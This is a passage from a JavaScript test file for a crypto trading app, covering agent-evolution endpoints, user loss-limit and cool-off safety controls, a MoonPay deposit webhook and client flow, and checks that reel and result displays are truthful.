          headers: { "Content-Type": "application/json", "x-session-id": sid },
          body: JSON.stringify({ elo: evoTestElo(gen, ratings,
            { mom: 25 + gen * 10, vol: 25 + gen * 10, pol: 25 + gen * 10, sen: 25 + gen * 10, risk: 25 + gen * 10 },
            wins) }),
        });
        return { status: res.status, data: await res.json() };
      };

      const r0 = await postElo(0, EVO_RATINGS_0, EVO_W25);
      expect(r0.status).toBe(200);
      expect(r0.data.success).toBe(true);
      expect(r0.data.evolution.processed).toBe(0);

      const r1 = await postElo(1, { mom: 1290, vol: 1210, pol: 1140, sen: 1200, risk: 1200 },
        { mom: 20, vol: 19, pol: 14, sen: 18, risk: 18 });
      expect(r1.status).toBe(200);
      expect(r1.data.evolution.processed).toBe(1);
      expect(r1.data.evolution.generations).toEqual([1]);
      expect(r1.data.evolution.lastEvent.leader).toBe("mom");
      expect(r1.data.evolution.genomes.pol).toBeDefined();
      expect(r1.data.evolution.genomes.risk).toBeUndefined();

      const get = await fetch(`${base}/api/evolution/${ADDR}`, { headers: { "x-session-id": sid } });
      const getData = await get.json();
      expect(get.status).toBe(200);
      expect(getData.evolution.lastProcessedGeneration).toBe(1);
      expect(getData.evolution.versions.pol.status).toBe("ON_PIP");
      expect(getData.labGate.passes).toBe(0);

      const noSession = await fetch(`${base}/api/evolution/${ADDR}`);
      expect(noSession.status).toBe(401);

      const wrongAddr = await fetch(`${base}/api/evolution/${OTHER}`, { headers: { "x-session-id": sid } });
      expect(wrongAddr.status).toBe(403);
    } finally {
      await new Promise((resolve) => server.close(resolve));
    }
  });

  it("GET /api/lab-results returns the indexed rounds and totals (zero passes)", async () => {
    const app = require("./server.js");
    const server = app.listen(0);
    const base = `http://127.0.0.1:${server.address().port}`;
    try {
      const res = await fetch(`${base}/api/lab-results`);
      const data = await res.json();
      expect(res.status).toBe(200);
      expect(data.success).toBe(true);
      expect(data.totals.passes).toBe(0);
      expect(data.totals.gatedTests).toBeGreaterThanOrEqual(100);
      expect(data.rounds.length).toBeGreaterThanOrEqual(10);
    } finally {
      await new Promise((resolve) => server.close(resolve));
    }
  });

  it("an evolution failure never breaks the ELO save", async () => {
    const app = require("./server.js");
    const db = require("./data/database.js");
    const server = app.listen(0);
    const base = `http://127.0.0.1:${server.address().port}`;
    const real = app.evolutionService;
    try {
      app.setEvolutionService({ processEloSync: () => { throw new Error("boom"); } });
      // Same direct-session approach as the test above (sign-in limiter
      // is exhausted by the earlier hammer test).
      const sid = db.createSession(ADDR, 0).id;
      const res = await fetch(`${base}/api/user/elo/${ADDR}`, {
        method: "POST",
        headers: { "Content-Type": "application/json", "x-session-id": sid },
        body: JSON.stringify({ elo: evoTestElo(0, EVO_RATINGS_0, EVO_M25, EVO_W25) }),
      });
      const data = await res.json();
      expect(res.status).toBe(200);
      expect(data.success).toBe(true);
      expect(data.evolution.error).toContain("evolution failed");
    } finally {
      app.setEvolutionService(real);
      await new Promise((resolve) => server.close(resolve));
    }
  });
});

describe("Evolution — Client Wiring", () => {
  it("index.html shows the evolution panel with generation, PIPs, retirements, ancestry and the lab-gate disclaimer", () => {
    const fs = require("fs");
    const path = require("path");
    const html = fs.readFileSync(path.join(__dirname, "index.html"), "utf8");
    expect(html).toContain('id="evolution"');
    expect(html).toContain("renderEvolution");
    expect(html).toContain("/api/evolution/");
    expect(html).toContain("applyEvolutionGenomes");
    expect(html).toContain("Lab gate:");
    expect(html).toContain("no trading edge found");
    expect(html).toContain("noise");
    expect(html).toContain("agentGenomes");
  });

  it("getWeightedConsensus accepts conviction floors and updateAgentWeights uses per-agent learn rates", () => {
    const fs = require("fs");
    const path = require("path");
    const html = fs.readFileSync(path.join(__dirname, "index.html"), "utf8");
    expect(html).toContain("function getWeightedConsensus(votingAgents, agentKeys, convictionFloors)");
    expect(html).toContain("getWeightedConsensus(votingAgents, votingAgentKeys, convictionFloors)");
    expect(html).toContain("agentGenomes[key].learnRate");
  });

  it("elo-tournament-engine.js applies the server evolution summary after a sync", () => {
    const fs = require("fs");
    const path = require("path");
    const src = fs.readFileSync(path.join(__dirname, "elo-tournament-engine.js"), "utf8");
    expect(src).toContain("applyEvolutionGenomes");
    expect(src).toContain("d.evolution.applied");
  });
});

// ===== UI FIXES (2026-12-01): MoonPay deposit flow + Safety Controls panel =====
//
// Fix A: the $50/$100 deposit buttons called openDepositFlow() and the
// retry button called retryDeposit(), neither of which existed; moonpayInit()
// was never called. Fix B: the Safety Controls panel guarded on a
// `tradingEngine` global that was never loaded. The panel now talks to
// per-address server endpoints backed by SafetyControlsService.

describe("SafetyControlsService — Pure Transitions", () => {
  const svc = require("./services/SafetyControlsService.js");
  const NOW = 1800000000000; // fixed clock so the tests never depend on wall time

  it("defaults to a $50 limit with no pending increase and no cooling-off", () => {
    const s = svc.defaultSafetyState();
    expect(s.dailyLossLimit).toBe(50);
    expect(s.pendingLossLimit).toBe(null);
    expect(s.coolingUntil).toBe(0);
    expect(s.coolingEscalated).toBe(false);
    expect(svc.getEffectiveDailyLossLimit(s, NOW)).toBe(50);
  });

  it("applies a decrease immediately and an increase only after 24 hours", () => {
    const s = svc.defaultSafetyState();
    const lower = svc.requestLimitIncrease(s, 30, NOW);
    expect(lower.immediate).toBe(true);
    expect(s.dailyLossLimit).toBe(30);
    const inc = svc.requestLimitIncrease(s, 100, NOW);
    expect(inc.immediate).toBe(false);
    expect(inc.pendingLimit).toBe(100);
    expect(svc.getEffectiveDailyLossLimit(s, NOW)).toBe(30);
    expect(svc.getEffectiveDailyLossLimit(s, NOW + 24 * 3600000 + 1)).toBe(100);
    expect(s.pendingLossLimit).toBe(null);
  });

  it("rejects an invalid limit", () => {
    const s = svc.defaultSafetyState();
    expect(svc.requestLimitIncrease(s, 0, NOW).success).toBe(false);
    expect(svc.requestLimitIncrease(s, "abc", NOW).success).toBe(false);
    expect(s.dailyLossLimit).toBe(50);
  });

  it("locks trading for 24h on take-a-break and 7d on self-exclusion", () => {
    const s = svc.defaultSafetyState();
    const r24 = svc.triggerTakeABreak(s, 24, NOW);
    expect(r24.reason).toBe("USER_TAKE_A_BREAK");
    expect(s.coolingUntil).toBe(NOW + 24 * 3600000);
    expect(svc.isTradeExecutionBlocked(s, 0, NOW).blocked).toBe(true);
    const r168 = svc.triggerTakeABreak(s, 168, NOW);
    expect(r168.reason).toBe("SELF_EXCLUSION_7D");
    expect(s.coolingUntil).toBe(NOW + 168 * 3600000);
  });

  it("never shortens an existing longer lock", () => {
    const s = svc.defaultSafetyState();
    svc.triggerTakeABreak(s, 168, NOW);
    svc.triggerTakeABreak(s, 24, NOW);
    expect(s.coolingUntil).toBe(NOW + 168 * 3600000);
  });

  it("escalates to an un-overrideable 7-day cool-off on a second loss-limit hit in 7 days", () => {
    const s = svc.defaultSafetyState();
    const h1 = svc.recordDailyLossHit(s, NOW);
    expect(h1.coolingEscalated).toBe(false);
    expect(h1.coolingReason).toBe("DAILY_LOSS_LIMIT");
    // Age the first hit past the 1-hour debounce, still inside 7 days.
    s.dailyLossHits[0] = NOW - 2 * 3600000;
    const h2 = svc.recordDailyLossHit(s, NOW);
    expect(h2.coolingEscalated).toBe(true);
    expect(h2.coolingReason).toBe("ESCALATED_7D");
    expect(s.coolingUntil).toBe(NOW + 7 * 24 * 3600000);
  });

  it("overrides a 24h break but refuses an escalated 7-day lock", () => {
    const s = svc.defaultSafetyState();
    svc.triggerTakeABreak(s, 24, NOW);
    const ok = svc.overrideCoolingOff(s, NOW);
    expect(ok.success).toBe(true);
    expect(s.coolingUntil).toBe(0);
    svc.recordDailyLossHit(s, NOW);
    s.dailyLossHits[0] = NOW - 2 * 3600000;
    svc.recordDailyLossHit(s, NOW);
    expect(s.coolingEscalated).toBe(true);
    const refused = svc.overrideCoolingOff(s, NOW);
    expect(refused.success).toBe(false);
    expect(s.coolingUntil).toBeGreaterThan(NOW);
  });

  it("blocks execution at the daily loss limit and records the hit", () => {
    const s = svc.defaultSafetyState();
    expect(svc.isTradeExecutionBlocked(s, -20, NOW).blocked).toBe(false);
    const blocked = svc.isTradeExecutionBlocked(s, -50, NOW);
    expect(blocked.blocked).toBe(true);
    expect(blocked.reason).toBe("DAILY_LOSS_LIMIT");
    expect(s.dailyLossHits.length).toBe(1);
    expect(s.coolingUntil).toBeGreaterThan(NOW);
  });

  it("normalises a partial/legacy state and reports the public shape", () => {
    const s = svc.normaliseState({ dailyLossLimit: 25 });
    expect(s.dailyLossLimit).toBe(25);
    expect(s.pendingLossLimit).toBe(null);
    expect(s.coolingEscalated).toBe(false);
    const pub = svc.toPublicState(s, NOW);
    expect(pub.effectiveLimit).toBe(25);
    expect(pub.dailyLossLimit).toBe(25);
  });
});

describe("Safety State — Database Persistence", () => {
  const db = require("./data/database.js");
  const ADDR = "0xSAFETYDB" + Date.now().toString(36).toUpperCase() + "000000000000000000000000";

  it("round-trips a per-address safety state", () => {
    const state = {
      dailyLossLimit: 30,
      pendingLossLimit: 100,
      limitIncreaseEffectiveAt: 1800000000000,
      dailyLossHits: [1799999999999],
      coolingUntil: 1800000000000,
      coolingReason: "USER_TAKE_A_BREAK",
      coolingEscalated: false,
    };
    const saved = db.saveSafetyState(ADDR, state);
    expect(saved).toBeDefined();
    expect(saved.safety.dailyLossLimit).toBe(30);
    const got = db.getSafetyState(ADDR);
    expect(got.safety.coolingReason).toBe("USER_TAKE_A_BREAK");
    expect(got.safety.dailyLossHits).toEqual([1799999999999]);
    // Cleanup so the test address never leaks into the real DB file.
    delete db.data.safety[ADDR.toLowerCase()];
    db.save();
    expect(db.getSafetyState(ADDR)).toBe(null);
  });

  it("returns null for unknown addresses and bad input", () => {
    expect(db.getSafetyState("0xNOBODY0000000000000000000000000000")).toBe(null);
    expect(db.saveSafetyState(null, {})).toBe(null);
    expect(db.saveSafetyState(ADDR, null)).toBe(null);
    expect(db.getSafetyState(null)).toBe(null);
  });
});

describe("Safety Controls — HTTP Endpoints", () => {
  const app = require("./server.js");
  const db = require("./data/database.js");

  // Fresh address per test (same lesson as the evolution HTTP fix: the
  // state persists in trade_arena.json, so a fixed address fails on
  // repeat runs).
  const mkAddr = () =>
    "0xSAFETY" +
    Date.now().toString(36).toUpperCase() +
    Math.floor(Math.random() * 0xffffff).toString(16).toUpperCase().padStart(6, "0");

  const post = async (base, sid, addr, body) => {
    const res = await fetch(`${base}/api/user/safety/${addr}`, {
      method: "POST",
      headers: { "Content-Type": "application/json", "x-session-id": sid },
      body: JSON.stringify(body),
    });
    return { status: res.status, data: await res.json() };
  };
  const get = async (base, sid, addr) => {
    const headers = sid ? { "x-session-id": sid } : {};
    const res = await fetch(`${base}/api/user/safety/${addr}`, { headers });
    return { status: res.status, data: await res.json() };
  };

  it("GET returns defaults for the owner, 401 without a session, 403 for another address", async () => {
    const ADDR = mkAddr();
    const OTHER = mkAddr();
    const server = app.listen(0);
    const base = `http://127.0.0.1:${server.address().port}`;
    try {
      const sid = db.createSession(ADDR, 0).id;
      const ok = await get(base, sid, ADDR);
      expect(ok.status).toBe(200);
      expect(ok.data.success).toBe(true);
      expect(ok.data.safety.effectiveLimit).toBe(50);
      expect(ok.data.safety.coolingUntil).toBe(0);
      const noSession = await get(base, null, ADDR);
      expect(noSession.status).toBe(401);
      const wrong = await get(base, sid, OTHER);
      expect(wrong.status).toBe(403);
    } finally {
      await new Promise((resolve) => server.close(resolve));
    }
  });

  it("POST requestLimitIncrease: decrease applies immediately, increase pends 24h, and both persist", async () => {
    const ADDR = mkAddr();
    const server = app.listen(0);
    const base = `http://127.0.0.1:${server.address().port}`;
    try {
      const sid = db.createSession(ADDR, 0).id;
      const down = await post(base, sid, ADDR, { action: "requestLimitIncrease", newLimit: 30 });
      expect(down.status).toBe(200);
      expect(down.data.immediate).toBe(true);
      expect(down.data.safety.effectiveLimit).toBe(30);
      const up = await post(base, sid, ADDR, { action: "requestLimitIncrease", newLimit: 100 });
      expect(up.status).toBe(200);
      expect(up.data.immediate).toBe(false);
      expect(up.data.pendingLimit).toBe(100);
      expect(up.data.safety.effectiveLimit).toBe(30);
      // Persistence: a fresh GET sees the same state.
      const again = await get(base, sid, ADDR);
      expect(again.data.safety.dailyLossLimit).toBe(30);
      expect(again.data.safety.pendingLossLimit).toBe(100);
      const bad = await post(base, sid, ADDR, { action: "requestLimitIncrease", newLimit: 0 });
      expect(bad.status).toBe(400);
    } finally {
      await new Promise((resolve) => server.close(resolve));
    }
  });

  it("POST triggerTakeABreak locks trading, override clears a 24h break but not an escalated lock", async () => {
    const ADDR = mkAddr();
    const server = app.listen(0);
    const base = `http://127.0.0.1:${server.address().port}`;
    try {
      const sid = db.createSession(ADDR, 0).id;
      const brk = await post(base, sid, ADDR, { action: "triggerTakeABreak", durationHours: 24 });
      expect(brk.status).toBe(200);
      expect(brk.data.reason).toBe("USER_TAKE_A_BREAK");
      expect(brk.data.coolingUntil).toBeGreaterThan(Date.now());
      const locked = await get(base, sid, ADDR);
      expect(locked.data.safety.coolingUntil).toBeGreaterThan(Date.now());
      const over = await post(base, sid, ADDR, { action: "overrideCoolingOff" });
      expect(over.status).toBe(200);
      expect(over.data.success).toBe(true);
      const cleared = await get(base, sid, ADDR);
      expect(cleared.data.safety.coolingUntil).toBe(0);
      // Escalate: two loss-limit hits, then override must be refused.
      await post(base, sid, ADDR, { action: "recordLossLimitHit" });
      // Age the first hit past the 1-hour debounce via the stored state.
      const rec = db.getSafetyState(ADDR);
      rec.safety.dailyLossHits[0] = Date.now() - 2 * 3600000;
      db.saveSafetyState(ADDR, rec.safety);
      const h2 = await post(base, sid, ADDR, { action: "recordLossLimitHit" });
      expect(h2.data.safety.coolingEscalated).toBe(true);
      const refused = await post(base, sid, ADDR, { action: "overrideCoolingOff" });
      expect(refused.status).toBe(403);
      expect(refused.data.success).toBe(false);
    } finally {
      await new Promise((resolve) => server.close(resolve));
    }
  });

  it("POST rejects an unknown action", async () => {
    const ADDR = mkAddr();
    const server = app.listen(0);
    const base = `http://127.0.0.1:${server.address().port}`;
    try {
      const sid = db.createSession(ADDR, 0).id;
      const r = await post(base, sid, ADDR, { action: "explode" });
      expect(r.status).toBe(400);
    } finally {
      await new Promise((resolve) => server.close(resolve));
    }
  });
});

describe("Safety Controls — Swap Path Cooling Enforcement", () => {
  const server = require("./server.js");
  const db = require("./data/database.js");
  const ADDR =
    "0xSAFETYSWAP" +
    Date.now().toString(36).toUpperCase() +
    Math.floor(Math.random() * 0xffffff).toString(16).toUpperCase().padStart(6, "0");

  const mockRes = () => {
    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };
    return { res, status: () => statusCode, json: () => jsonResponse };
  };

  it("refuses a swap for an address in cooling-off, before any pricing", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = 0;
    const route = server.router.stack.find((l) => l.route && l.route.path === "/api/wallet/swap");
    expect(Boolean(route)).toBe(true);
    const handlerLayer = route.route.stack.find((l) => l.name === "handleSwapRequest");
    expect(Boolean(handlerLayer)).toBe(true);
    // Put this address into a 24h take-a-break via the service, persisted.
    const svc = require("./services/SafetyControlsService.js");
    const state = svc.defaultSafetyState();
    svc.triggerTakeABreak(state, 24);
    db.saveSafetyState(ADDR, state);
    try {
      const m = mockRes();
      await handlerLayer.handle(
        { body: { traderAddress: ADDR, fromToken: "WETH", toToken: "USDC", amount: 0.001 } },
        m.res,
        () => {}
      );
      expect(m.status()).toBe(503);
      expect(m.json().success).toBe(false);
      expect(m.json().error).toBe("USER_TAKE_A_BREAK");
      expect(m.json().coolingUntil).toBeGreaterThan(Date.now());
    } finally {
      delete db.data.safety[ADDR.toLowerCase()];
      db.save();
    }
  });

  it("lets a non-cooling address past the cooling check (reaches size validation)", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = 0;
    const route = server.router.stack.find((l) => l.route && l.route.path === "/api/wallet/swap");
    const handlerLayer = route.route.stack.find((l) => l.name === "handleSwapRequest");
    const m = mockRes();
    // No amount at all: if the cooling check passed, validation rejects with 400.
    await handlerLayer.handle(
      { body: { traderAddress: ADDR, fromToken: "WETH", toToken: "USDC" } },
      m.res,
      () => {}
    );
    expect(m.status()).toBe(400);
    expect(m.json().error).toContain("Missing size");
  });
});

describe("MoonPay Webhook — externalTransactionId passthrough", () => {
  const server = require("./server.js");
  const crypto = require("crypto");

  const signRaw = (secret, raw) =>
    crypto.createHmac("sha256", secret).update(raw).digest("hex");

  const findRoute = (path) =>
    server.router.stack.find((layer) => layer.route && layer.route.path === path);

  const callRoute = (route, req) => {
    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };
    route.route.stack[0].handle(req, res);
    return { statusCode, jsonResponse };
  };

  it("stores externalTransactionId on the deployment event and filters GET /api/deployments by it", async () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    process.env.MOONPAY_WEBHOOK_SECRET = "secret_12345";
    const extId = "tx_webhooktest_" + Date.now();
    try {
      const body = {
        status: "completed",
        amount: 50,
        walletAddress: "0x1234567890123456789012345678901234567890",
        externalTransactionId: extId,
        transactionId: "mp_tx_1",
      };
      const raw = JSON.stringify(body);
      const route = findRoute("/api/webhooks/moonpay/deposit");
      expect(Boolean(route)).toBe(true);
      const out = callRoute(route, {
        headers: { "x-moonpay-signature": signRaw("secret_12345", raw) },
        body,
        rawBody: Buffer.from(raw),
      });
      expect(out.statusCode).toBe(200);
      expect(out.jsonResponse.success).toBe(true);
      expect(out.jsonResponse.deployment.deposit.externalTransactionId).toBe(extId);
      // The deployments list endpoint filters by the same id (live HTTP).
      const listener = server.listen(0);
      const base = `http://127.0.0.1:${listener.address().port}`;
      try {
        const res = await fetch(base + "/api/deployments?externalTransactionId=" + encodeURIComponent(extId));
        const data = await res.json();
        expect(data.success).toBe(true);
        expect(data.count).toBe(1);
        expect(data.deployments[0].deposit.externalTransactionId).toBe(extId);
        const none = await fetch(base + "/api/deployments?externalTransactionId=tx_no_such_deposit");
        const noneData = await none.json();
        expect(noneData.count).toBe(0);
      } finally {
        await new Promise((resolve) => listener.close(resolve));
      }
    } finally {
      if (originalSecret === undefined) delete process.env.MOONPAY_WEBHOOK_SECRET;
      else process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
    }
  });
});

describe("MoonPay Deposit Flow — openDepositFlow / retryDeposit", () => {
  const fs = require("fs");
  const vm = require("vm");

  // Run the real client file in a sandbox with a stubbed widget SDK, a
  // stubbed DOM, and a stubbed /api/config — the way the Deposit button
  // path runs in the browser.
  const runClient = (opts) => {
    const o = opts || {};
    const walletAddress =
      o.walletAddress === undefined
        ? "0x1234567890123456789012345678901234567890"
        : o.walletAddress;
    const serverKey = o.serverKey === undefined ? "pk_test_serverkey1234567890" : o.serverKey;
    const captured = { widgetOpts: null, shown: false, toasts: [], openedUrls: [], widgetEvents: {} };
    const els = {};
    const makeEl = () => ({ style: {}, textContent: "", innerHTML: "" });
    const store = new Map();
    const sandbox = {
      console,
      location: { origin: "http://localhost:3001" },
      showToast: (msg, type) => { captured.toasts.push({ msg, type }); },
      getPrivyAddress: () => walletAddress,
      document: {
        getElementById: (id) => {
          if (!els[id]) els[id] = makeEl();
          return els[id];
        },
        createElement: () => ({ async: false, src: "", onload: null, onerror: null }),
        head: { appendChild: () => {} },
      },
      localStorage: {
        getItem: (k) => (store.has(k) ? store.get(k) : null),
        setItem: (k, v) => { store.set(k, String(v)); },
        removeItem: (k) => { store.delete(k); },
      },
      fetch: async (url) => {
        if (String(url).includes("/api/config")) {
          return { ok: true, json: async () => ({ moonpayPublishableKey: serverKey }) };
        }
        if (String(url).includes("/api/deployments")) {
          return { ok: true, json: async () => ({ success: true, deployments: o.deployments || [] }) };
        }
        return { ok: false, json: async () => ({}) };
      },
      setTimeout,
      clearTimeout,
    };
    sandbox.window = sandbox;
    sandbox.window.open = (url) => { captured.openedUrls.push(url); };
    sandbox.MoonPayWidget = class {
      constructor(widgetOpts) {
        captured.widgetOpts = widgetOpts;
        this.handlers = {};
      }
      on(ev, fn) {
        this.handlers[ev] = fn;
        captured.widgetEvents[ev] = fn;
      }
      show() {
        captured.shown = true;
      }
    };
    vm.createContext(sandbox);
    vm.runInContext(fs.readFileSync("./moonpay-client.js", "utf8"), sandbox);
    return { sandbox, captured, els, opts: o };
  };

  it("defines openDepositFlow and retryDeposit and calls moonpayInit at app init", () => {
    const html = fs.readFileSync("./index.html", "utf8");
    expect(html.includes("moonpayInit()")).toBe(true);
    const client = fs.readFileSync("./moonpay-client.js", "utf8");
    expect(client.includes("window.openDepositFlow = openDepositFlow")).toBe(true);
    expect(client.includes("window.retryDeposit = retryDeposit")).toBe(true);
  });

  it("opens the widget with the chosen amount and shows the fee breakdown", async () => {
    const { sandbox, captured, els } = runClient({});
    const out = await sandbox.openDepositFlow(100);
    expect(out.success).toBe(true);
    expect(out.amount).toBe(100);
    expect(captured.widgetOpts.amount).toBe(100);
    expect(captured.widgetOpts.currency).toBe("usdc");
    expect(captured.widgetOpts.walletAddress).toBe("0x1234567890123456789012345678901234567890");
    expect(captured.widgetOpts.apiKey).toBe("pk_test_serverkey1234567890");
    expect(typeof captured.widgetOpts.externalTransactionId).toBe("string");
    expect(captured.widgetOpts.externalTransactionId.startsWith("tx_")).toBe(true);
    expect(captured.shown).toBe(true);
    expect(els.feeBreakdown.style.display).toBe("block");
    expect(els.depositAmountDisplay.textContent).toBe("$100.00");
    expect(els.moonpayFeeDisplay.textContent).toBe("$3.50");
    expect(els.networkFeeDisplay.textContent).toBe("$1.50");
    expect(els.totalAmountDisplay.textContent).toBe("$105.00");
    sandbox.moonpayCancelPoll();
  });

  it("retryDeposit re-opens the last amount, defaulting to $50 with no history", async () => {
    const { sandbox, captured } = runClient({});
    await sandbox.openDepositFlow(100);
    expect(captured.widgetOpts.amount).toBe(100);
    captured.widgetOpts = null;
    captured.shown = false;
    await sandbox.retryDeposit();
    expect(captured.widgetOpts.amount).toBe(100);
    expect(captured.shown).toBe(true);
    sandbox.moonpayCancelPoll();
    const fresh = runClient({});
    await fresh.sandbox.retryDeposit();
    expect(fresh.captured.widgetOpts.amount).toBe(50);
    fresh.sandbox.moonpayCancelPoll();
  });

  it("refuses a live server key: no widget, honest error", async () => {
    const { sandbox, captured, els } = runClient({ serverKey: "pk_live_abcdef123456" });
    const out = await sandbox.openDepositFlow(50);
    expect(out.success).toBe(false);
    expect(captured.widgetOpts).toBe(null);
    expect(captured.shown).toBe(false);
    expect(els.depositError.style.display).toBe("block");
    expect(els.errorMessage.textContent).toContain("Live");
  });

  it("fails safe with no wallet connected", async () => {
    const { sandbox, captured } = runClient({ walletAddress: null });
    const out = await sandbox.openDepositFlow(50);
    expect(out.success).toBe(false);
    expect(captured.widgetOpts).toBe(null);
    expect(captured.shown).toBe(false);
    expect(captured.toasts.length).toBe(1);
    expect(captured.toasts[0].msg).toContain("Please sign in first");
  });

  it("widget complete means submitted, not confirmed — and confirmation credits nothing", async () => {
    const o = { deployments: [] };
    const { sandbox, captured, els } = runClient(o);
    const gh = sandbox.document.getElementById("ghBalance");
    gh.textContent = "$50.00";
    sandbox.globalAutoToggle = () => { captured.autoToggled = true; };
    sandbox.addBot = () => { captured.botAdded = true; };
    const out = await sandbox.openDepositFlow(50);
    expect(out.success).toBe(true);
    const extId = captured.widgetOpts.externalTransactionId;
    // Widget checkout finished: status is "waiting for confirmation",
    // balance untouched, no bot deployed, no AUTO started.
    captured.widgetEvents.complete({});
    expect(els.cStatus.innerHTML).toContain("waiting for confirmation");
    expect(gh.textContent).toBe("$50.00");
    expect(captured.autoToggled).toBe(undefined);
    expect(captured.botAdded).toBe(undefined);
    // The server now confirms it (webhook → deployment event): poll fast.
    o.deployments = [
      {
        id: "ev1",
        type: "BOT_DEPLOYMENT_TRIGGERED",
        status: "QUEUED",
        source: "moonpay",
        created: Date.now(),
        deposit: {
          amount: 50,
          destination: "0x1234567890123456789012345678901234567890",
          externalTransactionId: extId,
          source: "moonpay",
          confirmedAt: Date.now(),
        },
      },
    ];
    sandbox.moonpayPollDeposit(extId, { intervalMs: 5, maxAttempts: 10 });
    await new Promise((r) => setTimeout(r, 60));
    expect(els.cStatus.innerHTML).toContain("confirmed");
    expect(captured.toasts.some((t) => t.msg.includes("USDC deposited"))).toBe(true);
    // Still nothing credited and nothing auto-started on confirmation either.
    expect(gh.textContent).toBe("$50.00");
    expect(captured.autoToggled).toBe(undefined);
    expect(captured.botAdded).toBe(undefined);
    sandbox.moonpayCancelPoll();
  });

  it("polling gives up honestly when the webhook never confirms", async () => {
    const { sandbox, els } = runClient({ deployments: [] });
    sandbox.moonpayPollDeposit("tx_never_confirms", { intervalMs: 5, maxAttempts: 2 });
    await new Promise((r) => setTimeout(r, 50));
    expect(els.cStatus.innerHTML).toContain("still pending");
    sandbox.moonpayCancelPoll();
  });

  it("resolveMoonPayApiKey: server test key wins, live is blocked, placeholder means absent", () => {
    const { sandbox } = runClient({});
    const r1 = sandbox.moonpayResolveApiKey("pk_test_server", "pk_test_bundled");
    expect(r1.key).toBe("pk_test_server");
    expect(r1.source).toBe("server");
    expect(r1.sandbox).toBe(true);
    const r2 = sandbox.moonpayResolveApiKey("pk_live_x", "pk_test_bundled");
    expect(r2.key).toBe(null);
    expect(r2.liveBlocked).toBe(true);
    const r3 = sandbox.moonpayResolveApiKey("", "pk_test_bundled");
    expect(r3.key).toBe("pk_test_bundled");
    expect(r3.source).toBe("bundled");
    const r4 = sandbox.moonpayResolveApiKey("your_moonpay_api_key_here", "pk_test_bundled");
    expect(r4.key).toBe("pk_test_bundled");
    const r5 = sandbox.moonpayResolveApiKey("", "");
    expect(r5.key).toBe(null);
  });

  it("moonpayInit reports sandbox mode with a server test key and live-blocked with a live key", async () => {
    const { sandbox, els } = runClient({});
    const init = await sandbox.moonpayInit();
    expect(init.isConfigured).toBe(true);
    expect(init.isSandbox).toBe(true);
    expect(init.mode).toBe("sandbox");
    expect(els.moonpayModeNote.textContent).toContain("sandbox");
    const live = runClient({ serverKey: "pk_live_abcdef123456" });
    const initLive = await live.sandbox.moonpayInit();
    expect(initLive.mode).toBe("live-blocked");
    expect(initLive.isConfigured).toBe(false);
  });
});

describe("UI Fixes — Client Wiring (static)", () => {
  const fs = require("fs");

  it("removes every tradingEngine guard from index.html (panel now talks to the server)", () => {
    const html = fs.readFileSync("./index.html", "utf8");
    expect(html.includes("typeof tradingEngine")).toBe(false);
    expect(html.includes("/api/user/safety/")).toBe(true);
    expect(html.includes("postSafetyAction")).toBe(true);
    expect(html.includes("refreshSafetyState")).toBe(true);
  });

  it("drops the old fake-success deposit behaviour from moonpay-client.js", () => {
    const client = fs.readFileSync("./moonpay-client.js", "utf8");
    expect(client.includes("updateBalanceDisplay(amount)")).toBe(false);
    expect(client.includes("deployBotsAfterDeposit(amount)")).toBe(false);
    expect(client.includes("handleDepositConfirmed")).toBe(true);
    expect(client.includes("waiting for confirmation")).toBe(true);
  });

  it("keeps the deposit buttons and fee breakdown markup", () => {
    const html = fs.readFileSync("./index.html", "utf8");
    expect(html.includes('onclick="openDepositFlow(50)"')).toBe(true);
    expect(html.includes('onclick="openDepositFlow(100)"')).toBe(true);
    expect(html.includes('onclick="retryDeposit()"')).toBe(true);
    expect(html.includes('id="feeBreakdown"')).toBe(true);
    expect(html.includes('id="moonpayModeNote"')).toBe(true);
  });
});
describe("Walkthrough Fixes — Truthful Reels & Floor Manager (2026-12-01)", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("fills reel tracks in deterministic pool order (no shuffle), so the landing symbol is the decision", () => {
    const start = html.indexOf("function fill(tid,pool)");
    expect(start > 0).toBe(true);
    const fn = html.slice(start, start + 1200);
    expect(fn.includes("[...pool,...pool,...pool]")).toBe(true);
    expect(fn.includes(".sort(()=>Math.random()")).toBe(false);
  });

  it("reel 3 uses the verdict pool (LONG/SHORT/HOLD), not a token repeat", () => {
    expect(html.includes("const VERDICT_SYMBOLS=")).toBe(true);
    expect(html.includes("fill(`mt2-${id}`,VERDICT_SYMBOLS)")).toBe(true);
    expect(html.includes("fill(`mt2-${id}`,TOKENS.slice(0,6))")).toBe(false);
  });

  it("animateReels lands all three reels on the middle copy so the centre shows the decision", () => {
    const start = html.indexOf("async function animateReels");
    expect(start > 0).toBe(true);
    const fn = html.slice(start, start + 1200);
    expect(fn.includes("ti+TOKENS.length")).toBe(true);
    expect(fn.includes("mi+METHODS_V1.length")).toBe(true);
    expect(fn.includes("vi+VERDICT_SYMBOLS.length")).toBe(true);
    expect(fn.includes("decision.method.includes('SHORT')")).toBe(true);
  });

  it("result overlay template carries no phantom WIN — neutral defaults until a real close", () => {
    expect(html.includes('id="mrtitle-${bot.id}">WIN!</div>')).toBe(false);
    expect(html.includes('id="mramt-${bot.id}">+$0</div>')).toBe(false);
    expect(html.includes('id="mrtitle-${bot.id}">—</div>')).toBe(true);
    expect(html.includes('id="mramt-${bot.id}">—</div>')).toBe(true);
  });

  it("showExitResult renders the close reason and the ELO movement the trade caused", () => {
    const start = html.indexOf("function showExitResult");
    expect(start > 0).toBe(true);
    const fn = html.slice(start, start + 5000);
    expect(fn.includes("pos._earlyExitReason")).toBe(true);
    expect(fn.includes("pos.eloDelta")).toBe(true);
    expect(fn.includes("ELO Δ")).toBe(true);
  });

  it("checkExit snapshots ELO around learnFromTrade and refreshes the machine line", () => {
    expect(html.includes("const eloBefore = readEloRatings()")).toBe(true);
    expect(html.includes("pos.eloDelta = eloDelta(eloBefore, readEloRatings())")).toBe(true);
    expect(html.includes("function updateMachineElo()")).toBe(true);
    expect(html.includes('id="melo-${bot.id}"')).toBe(true);
    // The open ELO Arena panel refreshes on every close, not just panel-open.
